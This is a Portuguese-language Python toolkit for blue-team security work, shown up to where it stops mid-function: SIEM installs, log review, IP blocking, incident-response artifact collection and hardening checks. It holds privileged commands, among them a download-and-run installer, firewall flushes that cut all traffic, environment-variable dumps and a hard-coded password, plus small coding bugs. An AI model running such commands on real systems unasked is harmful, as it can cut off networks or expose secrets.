#!/usr/bin/env python3
# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║          AOFR TECH · CYBERSECURITY TOOLKIT · ANGOLA 2025                    ║
# ║          Atitude · Orientação · Força · Resultado                           ║
# ║          Autor: Alfredo Ociola Francisco Romano                             ║
# ║          Versão: 2.0 · Universal (Windows CMD/PowerShell · Linux · macOS)  ║
# ╚══════════════════════════════════════════════════════════════════════════════╝

import subprocess
import sys
import os
import time
import datetime
import shutil
import platform
import ctypes
import tempfile
from typing import Optional

# ─────────────────────────────────────────────
#  DETECÇÃO DE PLATAFORMA
# ─────────────────────────────────────────────
IS_WINDOWS = platform.system() == "Windows"
IS_LINUX   = platform.system() == "Linux"
IS_MACOS   = platform.system() == "Darwin"
IS_POSIX   = os.name == "posix"

# ─────────────────────────────────────────────
#  SUPORTE A CORES ANSI (Windows 10+)
# ─────────────────────────────────────────────
def _enable_ansi_windows() -> bool:
    """Activa o suporte a ANSI no terminal Windows (CMD/PowerShell)."""
    if not IS_WINDOWS:
        return True
    try:
        kernel32 = ctypes.windll.kernel32
        # Obter handle do stdout
        handle = kernel32.GetStdHandle(-11)  # STD_OUTPUT_HANDLE
        # Obter modo actual
        mode = ctypes.c_ulong()
        if not kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
            return False
        # Activar ENABLE_VIRTUAL_TERMINAL_PROCESSING (0x0004)
        ENABLE_VT = 0x0004
        if not (mode.value & ENABLE_VT):
            kernel32.SetConsoleMode(handle, mode.value | ENABLE_VT)
        return True
    except Exception:
        return False

ANSI_SUPPORTED = _enable_ansi_windows()

# ─────────────────────────────────────────────
#  CORES ANSI
# ─────────────────────────────────────────────
class C:
    if ANSI_SUPPORTED:
        RESET   = "\033[0m"
        BOLD    = "\033[1m"
        DIM     = "\033[2m"
        CYAN    = "\033[96m"
        ORANGE  = "\033[38;5;214m"
        GREEN   = "\033[92m"
        PURPLE  = "\033[95m"
        RED     = "\033[91m"
        YELLOW  = "\033[93m"
        PINK    = "\033[38;5;213m"
        WHITE   = "\033[97m"
        BG_DARK = "\033[48;5;233m"
        LINE    = "\033[38;5;238m"
    else:
        # Sem cores em terminais antigos
        RESET = BOLD = DIM = CYAN = ORANGE = GREEN = PURPLE = ""
        RED = YELLOW = PINK = WHITE = BG_DARK = LINE = ""

AREA_COLORS = {
    1: C.CYAN,
    2: C.ORANGE,
    3: C.GREEN,
    4: C.PURPLE,
    5: C.RED,
    6: C.YELLOW,
    7: C.PINK,
}

# ─────────────────────────────────────────────
#  UTILITÁRIOS DO SISTEMA OPERATIVO
# ─────────────────────────────────────────────
def get_temp_dir() -> str:
    """Retorna directório temporário compatível com todos os SO."""
    return tempfile.gettempdir()

def normalize_path(path: str) -> str:
    """Normaliza separadores de path para o SO actual."""
    return os.path.normpath(path)

def make_dir(path: str) -> str:
    """Cria directório de forma cross-platform."""
    os.makedirs(path, exist_ok=True)
    return path

def path_join(*args) -> str:
    """Junta paths de forma cross-platform."""
    return os.path.join(*args)

# Directório temporário do toolkit
TOOLKIT_TMP = path_join(get_temp_dir(), "aofr_toolkit")

def get_ir_dir() -> str:
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    return path_join(get_temp_dir(), f"ir_aofr_{ts}")

# ─────────────────────────────────────────────
#  MAPEAMENTO DE COMANDOS CROSS-PLATFORM
# ─────────────────────────────────────────────
# Comandos que diferem entre Windows e Unix
CMD_MAP = {
    # (linux_cmd, windows_cmd)
    "clear_screen": ("clear", "cls"),
    "list_dir":     ("ls -la", "dir"),
    "who":          ("who", "query user"),
    "whoami":       ("whoami", "whoami"),
    "ifconfig":     ("ip addr show 2>/dev/null || ifconfig", "ipconfig /all"),
    "netstat":      ("ss -tulpn 2>/dev/null || netstat -tulpn", "netstat -ano"),
    "ps":           ("ps auxf", "tasklist /v"),
    "hostname":     ("hostname", "hostname"),
    "uname":        ("uname -a", "systeminfo | findstr /B /C:\"OS\""),
    "cat":          ("cat", "type"),
    "mkdir":        ("mkdir -p", "mkdir"),
    "rm":           ("rm -rf", "rmdir /s /q"),
    "copy":         ("cp", "copy"),
    "move":         ("mv", "move"),
    "find_files":   ("find", "where"),
    "hash_sha256":  ("sha256sum", "certutil -hashfile"),
    "hash_md5":     ("md5sum", "certutil -hashfile"),
    "curl":         ("curl", "curl"),       # curl disponível no Windows 10+
    "wget":         ("wget", "curl -O"),    # wget → curl no Windows
    "tar":          ("tar czf", "tar czf"), # tar nativo no Windows 10+
    "ping":         ("ping -c 4", "ping -n 4"),
    "traceroute":   ("traceroute", "tracert"),
    "nslookup":     ("nslookup", "nslookup"),
    "arp":          ("arp -a", "arp -a"),
    "sudo":         ("sudo ", ""),          # sudo não existe no Windows
    "apt_install":  ("sudo apt install -y", "choco install -y"),  # chocolatey
    "pip":          ("pip3", "pip"),
    "python":       ("python3", "python"),
    "service_status": ("systemctl status", "sc query"),
    "service_start":  ("sudo systemctl start", "net start"),
    "service_stop":   ("sudo systemctl stop", "net stop"),
    "env":          ("env", "set"),
    "echo_null":    ("2>/dev/null", "2>nul"),
    "dev_null":     ("/dev/null", "nul"),
    "path_sep":     ("/", "\\"),
}

def cmd(key: str) -> str:
    """Retorna o comando correcto para o SO actual."""
    linux_cmd, win_cmd = CMD_MAP.get(key, (key, key))
    return win_cmd if IS_WINDOWS else linux_cmd

def suppress_errors() -> str:
    """Retorna redireccionar de erros para null no SO actual."""
    return "2>nul" if IS_WINDOWS else "2>/dev/null"

def null_device() -> str:
    """Retorna dispositivo nulo do SO actual."""
    return "nul" if IS_WINDOWS else "/dev/null"

def sudo(command: str) -> str:
    """Adiciona sudo no Linux/macOS; no Windows não é necessário (requer Admin)."""
    if IS_WINDOWS:
        return command  # No Windows, executa directamente (requer privilégios Admin)
    return f"sudo {command}"

def apt_or_choco(package: str, choco_package: str = "") -> str:
    """Retorna comando de instalação correcto para o SO."""
    pkg = choco_package if choco_package else package
    if IS_WINDOWS:
        return f"choco install {pkg} -y {suppress_errors()}"
    return f"sudo apt install {package} -y {suppress_errors()}"

# ─────────────────────────────────────────────
#  BANNER
# ─────────────────────────────────────────────
def banner():
    os.system(cmd("clear_screen")[1] if IS_WINDOWS else "clear")
    w = shutil.get_terminal_size((100, 30)).columns
    print(C.CYAN + "═" * w + C.RESET)
    print(C.BOLD + C.CYAN + r"""
   █████╗  ██████╗ ███████╗██████╗     ████████╗███████╗ ██████╗██╗  ██╗
  ██╔══██╗██╔═══██╗██╔════╝██╔══██╗    ╚══██╔══╝██╔════╝██╔════╝██║  ██║
  ███████║██║   ██║█████╗  ██████╔╝       ██║   █████╗  ██║     ███████║
  ██╔══██║██║   ██║██╔══╝  ██╔══██╗       ██║   ██╔══╝  ██║     ██╔══██║
  ██║  ██║╚██████╔╝██║     ██║  ██║       ██║   ███████╗╚██████╗██║  ██║
  ╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚═╝  ╚═╝       ╚═╝   ╚══════╝ ╚═════╝╚═╝  ╚═╝
""" + C.RESET)
    plat_label = f"Windows {platform.release()}" if IS_WINDOWS else f"{platform.system()} {platform.release()}"
    print(C.ORANGE + C.BOLD + "  ⬡  Atitude · Orientação · Força · Resultado  ⬡".center(w) + C.RESET)
    print(C.DIM + f"  Alfredo Ociola Francisco Romano · CyberKit · Angola 2025 · {plat_label}".center(w) + C.RESET)
    print(C.CYAN + "═" * w + C.RESET)
    print()

# ─────────────────────────────────────────────
#  UTILITÁRIOS DE UI
# ─────────────────────────────────────────────
def section_header(num: int, title: str, subtitle: str):
    color = AREA_COLORS.get(num, C.CYAN)
    w = shutil.get_terminal_size((100, 30)).columns
    print()
    print(color + "▓" * w + C.RESET)
    print(color + C.BOLD + f"  ÁREA {num:02d}  ·  {title}" + C.RESET)
    print(C.DIM + f"  {subtitle}" + C.RESET)
    print(color + "▓" * w + C.RESET)

def subsection(title: str, area: int = 1):
    color = AREA_COLORS.get(area, C.CYAN)
    print()
    print(color + f"  ┌─ {title} " + "─" * max(0, 60 - len(title)) + "┐" + C.RESET)

def cmd_info(desc: str):
    print(C.DIM + f"  │  ℹ  {desc}" + C.RESET)

def print_cmd(c: str):
    prompt = "PS>" if IS_WINDOWS else "$"
    print(C.DIM + "  │  " + C.RESET + C.WHITE + f"{prompt} " + C.GREEN + c + C.RESET)

def success(msg: str):
    print(C.GREEN + f"  │  ✔  {msg}" + C.RESET)

def warn(msg: str):
    print(C.YELLOW + f"  │  ⚠  {msg}" + C.RESET)

def error(msg: str):
    print(C.RED + f"  │  ✘  {msg}" + C.RESET)

def info(msg: str):
    print(C.CYAN + f"  │  ►  {msg}" + C.RESET)

def divider(area: int = 1):
    color = AREA_COLORS.get(area, C.CYAN)
    print(color + "  └" + "─" * 68 + "┘" + C.RESET)

def scenario_header(title: str):
    w = shutil.get_terminal_size((100, 30)).columns
    print()
    print(C.GREEN + "  ╔" + "═" * (w - 4) + "╗" + C.RESET)
    print(C.GREEN + C.BOLD + f"  ║  ⬡ CENÁRIO REAL · {title}".ljust(w - 2) + "║" + C.RESET)
    print(C.GREEN + "  ╚" + "═" * (w - 4) + "╝" + C.RESET)

def pause_menu():
    print()
    print(C.DIM + "  Pressione " + C.CYAN + "ENTER" + C.DIM + " para continuar ou " +
          C.ORANGE + "q+ENTER" + C.DIM + " para voltar ao menu..." + C.RESET)
    r = input("  > ").strip().lower()
    return r != "q"

def platform_info():
    """Mostra informação da plataforma activa."""
    if IS_WINDOWS:
        info(f"Plataforma: Windows {platform.release()} ({platform.machine()})")
        info("Dica: Execute como Administrador para comandos privilegiados")
    elif IS_LINUX:
        info(f"Plataforma: Linux {platform.release()}")
    elif IS_MACOS:
        info(f"Plataforma: macOS {platform.mac_ver()[0]}")

# ─────────────────────────────────────────────
#  EXECUTOR DE COMANDOS UNIVERSAL
# ─────────────────────────────────────────────
def run(cmd_str: str, dry: bool = False, timeout: int = 30,
        capture: bool = False, shell: bool = True) -> Optional[str]:
    """
    Executa um comando shell de forma cross-platform.
    dry=True  → apenas exibe (modo seguro para comandos destrutivos).
    capture=True → retorna stdout como string.

    No Windows: usa cmd.exe via shell=True.
    No Linux/macOS: usa /bin/sh via shell=True.
    """
    print_cmd(cmd_str)
    if dry:
        warn("Modo DRY-RUN · Comando não executado (requer autorização / ambiente específico)")
        return None
    try:
        # No Windows, garantir que o encoding é correcto
        env = os.environ.copy()
        if IS_WINDOWS:
            env["PYTHONIOENCODING"] = "utf-8"

        result = subprocess.run(
            cmd_str,
            shell=True,
            text=True,
            capture_output=capture,
            timeout=timeout,
            env=env,
            encoding="utf-8",
            errors="replace"
        )
        if capture:
            return result.stdout.strip()
        if result.returncode == 0:
            success(f"Concluído (exit {result.returncode})")
        else:
            warn(f"Exit code {result.returncode}")
        return None
    except subprocess.TimeoutExpired:
        warn(f"Timeout após {timeout}s")
    except FileNotFoundError as e:
        error(f"Ferramenta não encontrada: {e}")
    except Exception as e:
        error(f"Erro: {e}")
    return None

def check_tool(name: str) -> bool:
    """Verifica se uma ferramenta está disponível no PATH."""
    # No Windows, também testar com extensão .exe
    if IS_WINDOWS:
        return shutil.which(name) is not None or shutil.which(f"{name}.exe") is not None
    return shutil.which(name) is not None

def run_python(code: str, dry: bool = False) -> Optional[str]:
    """Executa código Python inline de forma cross-platform."""
    python_exe = "python" if IS_WINDOWS else "python3"
    return run(f'{python_exe} -c "{code}"', dry=dry, capture=True)

# ─────────────────────────────────────────────
#  COMANDOS CROSS-PLATFORM ESPECÍFICOS
# ─────────────────────────────────────────────
def hash_file(filepath: str) -> str:
    """Gera comando de hash SHA-256 cross-platform."""
    if IS_WINDOWS:
        return f'certutil -hashfile "{filepath}" SHA256'
    return f"sha256sum {filepath}"

def md5_file(filepath: str) -> str:
    """Gera comando de hash MD5 cross-platform."""
    if IS_WINDOWS:
        return f'certutil -hashfile "{filepath}" MD5'
    return f"md5sum {filepath}"

def list_processes() -> str:
    """Lista processos em execução."""
    if IS_WINDOWS:
        return "tasklist /v"
    return f"ps auxf {suppress_errors()}"

def list_connections() -> str:
    """Lista conexões de rede activas."""
    if IS_WINDOWS:
        return "netstat -ano"
    return f"ss -tulpn {suppress_errors()} || netstat -tulpn {suppress_errors()}"

def list_open_files() -> str:
    """Lista ficheiros abertos (lsof equivalente)."""
    if IS_WINDOWS:
        return "handle.exe -a 2>nul || echo handle.exe nao disponivel (Sysinternals)"
    return f"lsof -n {suppress_errors()}"

def get_ip_info() -> str:
    """Informação de interfaces de rede."""
    if IS_WINDOWS:
        return "ipconfig /all"
    return f"ip addr show {suppress_errors()} || ifconfig {suppress_errors()}"

def get_routing_table() -> str:
    """Tabela de rotas."""
    if IS_WINDOWS:
        return "route print"
    return f"ip route show {suppress_errors()} || netstat -rn {suppress_errors()}"

def get_logged_users() -> str:
    """Utilizadores com sessão activa."""
    if IS_WINDOWS:
        return "query user 2>nul || quser 2>nul"
    return f"who {suppress_errors()} && w {suppress_errors()}"

def get_env_vars() -> str:
    """Variáveis de ambiente."""
    return "set" if IS_WINDOWS else "env"

def get_kernel_info() -> str:
    """Informação do kernel/OS."""
    if IS_WINDOWS:
        return 'systeminfo | findstr /B /C:"OS" /C:"System" /C:"Processor"'
    return "uname -a"

def find_files_modified(directory: str, hours: int = 24) -> str:
    """Ficheiros modificados nas últimas N horas."""
    if IS_WINDOWS:
        # PowerShell para find equivalente no Windows
        mins = hours * 60
        return (f'powershell -Command "Get-ChildItem -Path \'{directory}\' '
                f'-Recurse -ErrorAction SilentlyContinue | '
                f'Where-Object {{$_.LastWriteTime -gt (Get-Date).AddMinutes(-{mins})}} | '
                f'Select-Object FullName | Select-Object -First 20"')
    return f"find {directory} -mtime -1 -type f {suppress_errors()} | head -20"

def find_suid_files() -> str:
    """Ficheiros SUID (Linux) / executáveis com permissões elevadas (Windows)."""
    if IS_WINDOWS:
        return 'powershell -Command "Get-ChildItem C:\\ -Recurse -ErrorAction SilentlyContinue | Where-Object {$_.Extension -eq \'.exe\'} | Select-Object -First 20 FullName"'
    return f"find / -perm /4000 -type f {suppress_errors()} | grep -v '/usr/bin\\|/usr/sbin\\|/bin\\|/sbin' | head -20"

def get_cron_tasks() -> str:
    """Tarefas agendadas (cron Linux / Task Scheduler Windows)."""
    if IS_WINDOWS:
        return "schtasks /query /fo LIST /v 2>nul | findstr /B \"TaskName Status\" | head"
    return f"cat /etc/crontab {suppress_errors()} && ls /etc/cron.*/ {suppress_errors()}"

def get_failed_services() -> str:
    """Serviços com falha."""
    if IS_WINDOWS:
        return "sc query type= all state= inactive 2>nul | findstr SERVICE_NAME"
    return f"systemctl list-units --state=failed {suppress_errors()} | head -20"

def get_ssh_logs() -> str:
    """Logs de SSH (últimas 24h)."""
    if IS_WINDOWS:
        return 'powershell -Command "Get-EventLog -LogName Security -Newest 50 -InstanceId 4624,4625 -ErrorAction SilentlyContinue | Format-List TimeGenerated,Message"'
    return f"sudo journalctl --since '24 hours ago' -u ssh --no-pager {suppress_errors()} | tail -30 || echo 'SSH service not found'"

def get_open_ports() -> str:
    """Portas abertas localmente."""
    if IS_WINDOWS:
        return "netstat -ano | findstr LISTENING"
    return f"sudo ss -tulpn {suppress_errors()} | grep LISTEN || netstat -tulpn {suppress_errors()} | grep LISTEN"

def isolate_network_dry() -> list:
    """Comandos para isolar sistema da rede (DRY RUN)."""
    if IS_WINDOWS:
        return [
            "netsh advfirewall set allprofiles firewallpolicy blockinbound,blockoutbound",
            "netsh advfirewall firewall add rule name=\"IR-Allow-Admin\" dir=in action=allow remoteip=10.10.10.5 protocol=TCP localport=3389",
        ]
    return [
        "sudo iptables -F && sudo iptables -P INPUT DROP && sudo iptables -P OUTPUT DROP",
        "sudo iptables -A INPUT -s 10.10.10.5 -p tcp --dport 22 -j ACCEPT",
        "sudo iptables -A OUTPUT -d 10.10.10.5 -p tcp --sport 22 -j ACCEPT",
        "sudo ip route del default",
    ]

def block_malicious_domain(domain: str) -> str:
    """Bloqueia domínio via hosts file."""
    if IS_WINDOWS:
        hosts = r"C:\Windows\System32\drivers\etc\hosts"
        return f'echo 0.0.0.0 {domain} >> "{hosts}"'
    return f"echo '0.0.0.0 {domain}' | sudo tee -a /etc/hosts"

def disable_user(username: str) -> list:
    """Desactiva conta de utilizador comprometida."""
    if IS_WINDOWS:
        return [
            f"net user {username} /active:no",
            f"query session {username} 2>nul",
        ]
    return [
        f"sudo usermod -L {username} {suppress_errors()}",
        f"sudo pkill -u {username} {suppress_errors()}",
    ]

def archive_evidence(source_dir: str, archive_path: str) -> str:
    """Compacta artefactos de evidência."""
    if IS_WINDOWS:
        return f'tar czf "{archive_path}" "{source_dir}" 2>nul'
    return f"tar czf {archive_path} {source_dir} {suppress_errors()}"

def collect_ir_artifacts(ir_dir: str) -> list:
    """Lista de comandos para colecta de artefactos IR cross-platform."""
    p = lambda f: path_join(ir_dir, f)
    if IS_WINDOWS:
        return [
            (f'tasklist /v > "{p("ir_processos.txt")}"',        "Processos em execução"),
            (f'netstat -ano > "{p("ir_conexoes.txt")}"',         "Conexões de rede"),
            (f'query user > "{p("ir_utilizadores.txt")}" 2>nul', "Utilizadores activos"),
            (f'set > "{p("ir_env.txt")}"',                        "Variáveis de ambiente"),
            (f'systeminfo > "{p("ir_sysinfo.txt")}"',            "Informação do sistema"),
            (f'ipconfig /all > "{p("ir_network.txt")}"',         "Interfaces de rede"),
            (f'schtasks /query /fo LIST /v > "{p("ir_tasks.txt")}" 2>nul', "Tarefas agendadas"),
            (f'reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run > "{p("ir_autorun.txt")}" 2>nul', "Chaves Run (persistência)"),
            (f'wmic startup list full > "{p("ir_startup.txt")}" 2>nul', "Programas de arranque"),
        ]
    else:
        return [
            (f"ps auxf > {p('ir_processos.txt')} {suppress_errors()}", "Processos em execução"),
            (f"pstree -p > {p('ir_pstree.txt')} {suppress_errors()}", "Árvore de processos"),
            (f"ss -tulpn > {p('ir_conexoes.txt')} {suppress_errors()}", "Conexões de rede"),
            (f"netstat -anp > {p('ir_netstat.txt')} {suppress_errors()} || ss -anp > {p('ir_netstat.txt')} {suppress_errors()}", "Estado da rede"),
            (f"who > {p('ir_utilizadores.txt')} {suppress_errors()}", "Utilizadores activos"),
            (f"w > {p('ir_who.txt')} {suppress_errors()}", "Sessões activas"),
            (f"last -n 50 > {p('ir_logins.txt')} {suppress_errors()}", "Histórico de logins"),
            (f"lsof -n > {p('ir_lsof.txt')} {suppress_errors()}", "Ficheiros abertos"),
            (f"lsmod > {p('ir_modulos.txt')} {suppress_errors()}", "Módulos do kernel"),
            (f"env > {p('ir_env.txt')} {suppress_errors()}", "Variáveis de ambiente"),
        ]

# ─────────────────────────────────────────────
#  ÁREA 01 · ANALISTA DE SEGURANÇA
# ─────────────────────────────────────────────
def area_01():
    section_header(1, "ANALISTA DE SEGURANÇA", "Blue Team · SIEM · Monitoramento · Threat Intelligence")
    platform_info()

    # 1.1 Wazuh SIEM
    subsection("1.1 · WAZUH SIEM — Instalação e Gestão", 1)
    cmd_info("Instalar Wazuh All-in-One (Manager + Dashboard)")
    if IS_WINDOWS:
        warn("Wazuh Manager não suporta Windows nativamente. Use WSL2 ou Docker.")
        run('docker run -d --name wazuh-manager -p 1514:1514 -p 1515:1515 wazuh/wazuh-manager:latest 2>nul', dry=True)
    else:
        run("curl -sO https://packages.wazuh.com/4.7/wazuh-install.sh", dry=True)
        run("sudo bash wazuh-install.sh -a", dry=True)
    cmd_info("Verificar status dos serviços")
    if IS_WINDOWS:
        run("sc query WazuhSvc 2>nul || echo Wazuh nao instalado como servico Windows")
    else:
        run(f"sudo systemctl status wazuh-manager --no-pager {suppress_errors()} || echo 'wazuh-manager não instalado'")
        run(f"sudo systemctl status wazuh-dashboard --no-pager {suppress_errors()} || echo 'wazuh-dashboard não instalado'")
    cmd_info("Verificar agentes conectados")
    if IS_WINDOWS:
        run(r'"C:\Program Files (x86)\ossec-agent\agent-control.exe" -l 2>nul || echo Wazuh Agent nao instalado')
    else:
        run(f"sudo /var/ossec/bin/agent_control -l {suppress_errors()} || echo 'Wazuh não instalado neste sistema'")
    divider(1)

    # 1.2 Elastic SIEM
    subsection("1.2 · ELASTIC SIEM (ELK) — Docker Deploy", 1)
    cmd_info("Verificar se Docker está disponível")
    if check_tool("docker"):
        run("docker ps --format \"table {{.Names}}\\t{{.Status}}\" 2>nul | head -10")
        cmd_info("Pull e iniciar Elasticsearch + Kibana")
        run('docker pull docker.elastic.co/elasticsearch/elasticsearch:8.12.0', dry=True)
        run('docker run -d --name elasticsearch -e "discovery.type=single-node" -e "ELASTIC_PASSWORD=Angola@2025" -p 9200:9200 elasticsearch:8.12.0', dry=True)
        run('docker run -d --name kibana -e "ELASTICSEARCH_HOSTS=http://elasticsearch:9200" --link elasticsearch -p 5601:5601 kibana:8.12.0', dry=True)
    else:
        if IS_WINDOWS:
            warn("Docker não encontrado. Instale Docker Desktop: https://docs.docker.com/desktop/install/windows-install/")
        else:
            warn("Docker não encontrado. Instale com: sudo apt install docker.io -y")
    divider(1)

    # 1.3 Análise de Logs
    subsection("1.3 · ANÁLISE DE LOGS EM TEMPO REAL", 1)
    cmd_info("Últimas entradas do log do sistema")
    if IS_WINDOWS:
        run('powershell -Command "Get-EventLog -LogName System -Newest 20 -ErrorAction SilentlyContinue | Format-List TimeGenerated,EntryType,Message"')
    else:
        run(f"sudo tail -20 /var/log/syslog {suppress_errors()} || sudo journalctl -n 20 --no-pager {suppress_errors()} || echo 'Log não disponível'")
    cmd_info("Tentativas de login falhadas")
    if IS_WINDOWS:
        run('powershell -Command "Get-EventLog -LogName Security -InstanceId 4625 -Newest 20 -ErrorAction SilentlyContinue | Select-Object TimeGenerated,Message | Format-List"')
    else:
        run(f"grep 'Failed password' /var/log/auth.log {suppress_errors()} | awk '{{print $11}}' | sort | uniq -c | sort -rn | head -20 || echo 'auth.log não disponível'")
    cmd_info("Logins bem-sucedidos")
    if IS_WINDOWS:
        run('powershell -Command "Get-EventLog -LogName Security -InstanceId 4624 -Newest 20 -ErrorAction SilentlyContinue | Select-Object TimeGenerated,Message | Format-List"')
    else:
        run(f"grep 'Accepted password\\|Accepted publickey' /var/log/auth.log {suppress_errors()} | tail -20 || echo 'Sem registos'")
    divider(1)

    # 1.4 Threat Intelligence
    subsection("1.4 · THREAT INTELLIGENCE — Verificação de IOCs", 1)
    IP_SUSPEITO = "185.220.101.45"
    cmd_info(f"Verificar IP suspeito: {IP_SUSPEITO} via VirusTotal API")
    run(f'curl -s "https://www.virustotal.com/api/v3/ip_addresses/{IP_SUSPEITO}" -H "x-apikey: SEU_API_KEY_VIRUSTOTAL"', dry=True)
    cmd_info("Calcular hash de ficheiro suspeito")
    if IS_WINDOWS:
        run(f'certutil -hashfile "%SystemRoot%\\System32\\calc.exe" SHA256 2>nul')
    else:
        run(f"sha256sum /bin/ls {suppress_errors()} | head -1")
    cmd_info("Bloquear IP malicioso via Firewall")
    if IS_WINDOWS:
        run(f'netsh advfirewall firewall add rule name="BLOCK_{IP_SUSPEITO}" dir=in action=block remoteip={IP_SUSPEITO}', dry=True)
        run(f'netsh advfirewall firewall add rule name="BLOCK_{IP_SUSPEITO}_OUT" dir=out action=block remoteip={IP_SUSPEITO}', dry=True)
    else:
        run(f"sudo iptables -I INPUT -s {IP_SUSPEITO} -j DROP", dry=True)
        run(f"sudo iptables -I OUTPUT -d {IP_SUSPEITO} -j DROP", dry=True)
        run(f"sudo iptables-save | sudo tee /etc/iptables/rules.v4", dry=True)
    divider(1)

    # 1.5 Correlação de Eventos SIEM
    subsection("1.5 · CORRELAÇÃO DE EVENTOS — Regras Wazuh/SIEM", 1)
    cmd_info("Criar regra de alerta Wazuh para brute force SSH")
    RULE_CONTENT = '''<rule id="100001" level="10" frequency="5" timeframe="60">
  <if_matched_sid>5760</if_matched_sid>
  <same_source_ip />
  <description>Brute Force SSH detectado - Angola SOC</description>
  <group>authentication_failures,pci_dss_10.2.4</group>
</rule>'''
    info(f"Conteúdo da regra:\n{RULE_CONTENT}")
    divider(1)

    # 1.6 OpenVAS / Nmap
    subsection("1.6 · NMAP — Gestão de Vulnerabilidades", 1)
    TARGET = "127.0.0.1"
    if check_tool("nmap"):
        run(f"nmap -sV --script=default,safe {TARGET} -oN \"{path_join(get_temp_dir(), 'scan_aofr.txt')}\" {suppress_errors()} | head -30")
    else:
        if IS_WINDOWS:
            warn("nmap não encontrado. Instale em: https://nmap.org/download.html ou choco install nmap")
        else:
            warn("nmap não encontrado. Execute: sudo apt install nmap -y")

    # Cenário Real
    scenario_header("LOGIN SUSPEITO — BANCO ANGOLANO")
    cmd_info("PASSO 1 · Verificar histórico de logins suspeitos")
    if IS_WINDOWS:
        run('powershell -Command "Get-EventLog -LogName Security -InstanceId 4625 -Newest 10 -ErrorAction SilentlyContinue | Format-List"')
    else:
        run(f"grep 'Failed password' /var/log/auth.log {suppress_errors()} | tail -10 || echo 'Sem registos'")
    cmd_info("PASSO 2 · Bloqueio imediato do IP suspeito")
    if IS_WINDOWS:
        run('netsh advfirewall firewall add rule name="BLOCK_SUSPECT" dir=in action=block remoteip=91.108.4.0/24', dry=True)
    else:
        run("sudo iptables -I INPUT -s 91.108.4.0 -j DROP", dry=True)
        run("sudo iptables -I INPUT -s 91.108.4.0/24 -j DROP", dry=True)
    cmd_info("PASSO 3 · Reset de password")
    if IS_WINDOWS:
        run("net user director_financeiro * /domain", dry=True)
    else:
        run("sudo passwd -l director_financeiro", dry=True)
    divider(1)
    pause_menu()

# ─────────────────────────────────────────────
#  ÁREA 02 · ENGENHEIRO DE SEGURANÇA
# ─────────────────────────────────────────────
def area_02():
    section_header(2, "ENGENHEIRO DE SEGURANÇA", "Arquitectura · Firewall · VPN · DevSecOps · Hardening")
    platform_info()

    # 2.1 Firewall
    subsection("2.1 · FIREWALL — Configuração Profissional", 2)
    cmd_info("Política base restritiva")
    if IS_WINDOWS:
        run('netsh advfirewall set allprofiles firewallpolicy blockinbound,allowoutbound', dry=True)
        run('netsh advfirewall set allprofiles state on', dry=True)
        cmd_info("Permitir SSH/RDP apenas da rede interna")
        run('netsh advfirewall firewall add rule name="Allow-RDP-Internal" dir=in action=allow remoteip=192.168.10.0/24 protocol=TCP localport=3389', dry=True)
        cmd_info("Permitir HTTP/HTTPS")
        run('netsh advfirewall firewall add rule name="Allow-HTTP" dir=in action=allow protocol=TCP localport=80', dry=True)
        run('netsh advfirewall firewall add rule name="Allow-HTTPS" dir=in action=allow protocol=TCP localport=443', dry=True)
        cmd_info("Listar regras de firewall activas")
        run('netsh advfirewall firewall show rule name=all status=enabled 2>nul | head -30')
    else:
        run("sudo iptables -F", dry=True)
        run("sudo iptables -P INPUT DROP", dry=True)
        run("sudo iptables -P FORWARD DROP", dry=True)
        run("sudo iptables -P OUTPUT ACCEPT", dry=True)
        run("sudo iptables -A INPUT -i lo -j ACCEPT", dry=True)
        run("sudo iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT", dry=True)
        run("sudo iptables -A INPUT -p tcp --dport 22 -s 192.168.10.0/24 -j ACCEPT", dry=True)
        run("sudo iptables -A INPUT -p tcp --dport 443 -j ACCEPT", dry=True)
        run("sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT", dry=True)
        run(f"sudo iptables -L -n -v --line-numbers {suppress_errors()} || echo 'Sem permissão sudo'")
    divider(2)

    # 2.2 Hardening
    subsection("2.2 · HARDENING — Verificações de Segurança", 2)
    cmd_info("Informação do sistema operativo")
    run(get_kernel_info())
    cmd_info("Portas abertas (superfície de ataque)")
    run(get_open_ports())
    cmd_info("Serviços em execução")
    if IS_WINDOWS:
        run('sc query type= all state= running 2>nul | findstr SERVICE_NAME | head')
        cmd_info("Verificar conta Administrator activa")
        run('net user administrator 2>nul | findstr "Account active"')
        cmd_info("Verificar política de passwords")
        run('net accounts 2>nul')
        cmd_info("Verificar RDP habilitado")
        run('reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections 2>nul')
    else:
        run(f"sudo lynis audit system --quick {suppress_errors()} | tail -20 || echo 'Lynis não instalado'")
        run(f"cat /etc/ssh/sshd_config {suppress_errors()} | grep -E 'Protocol|PermitRootLogin|MaxAuthTries|PasswordAuthentication' || echo 'sshd_config não disponível'")
        run(f"sysctl net.ipv4.ip_forward net.ipv4.tcp_syncookies kernel.randomize_va_space {suppress_errors()}")
    divider(2)

    # 2.3 VPN
    subsection("2.3 · VPN — Configuração WireGuard/OpenVPN", 2)
    if IS_WINDOWS:
        cmd_info("WireGuard para Windows")
        run("winget install -e --id WireGuard.WireGuard 2>nul", dry=True)
        cmd_info("Alternativa: OpenVPN Community")
        run("winget install -e --id OpenVPNTechnologies.OpenVPN 2>nul", dry=True)
        cmd_info("Verificar adaptadores VPN activos")
        run(r'ipconfig /all | findstr "VPN"')
    else:
        run("sudo apt install wireguard -y {suppress_errors()}", dry=True)
        run("wg genkey | sudo tee /etc/wireguard/server_private.key | wg pubkey | sudo tee /etc/wireguard/server_public.key", dry=True)
        run(f"sudo wg show {suppress_errors()} || echo 'WireGuard não activo'")
    divider(2)

    # 2.4 DevSecOps
    subsection("2.4 · DEVSECOPS — Pipeline CI/CD Seguro", 2)
    cmd_info("SAST — Semgrep: análise estática de código")
    if check_tool("semgrep"):
        tmp = get_temp_dir()
        run(f'semgrep --config auto "{tmp}" --json {suppress_errors()} | head -30')
    else:
        warn(f"Semgrep não instalado. Execute: {'pip install semgrep' if IS_WINDOWS else 'pip3 install semgrep'}")
    cmd_info("Container scan — Trivy")
    if check_tool("trivy"):
        run(f"trivy image --severity CRITICAL,HIGH nginx:latest {suppress_errors()} | head -30")
    else:
        if IS_WINDOWS:
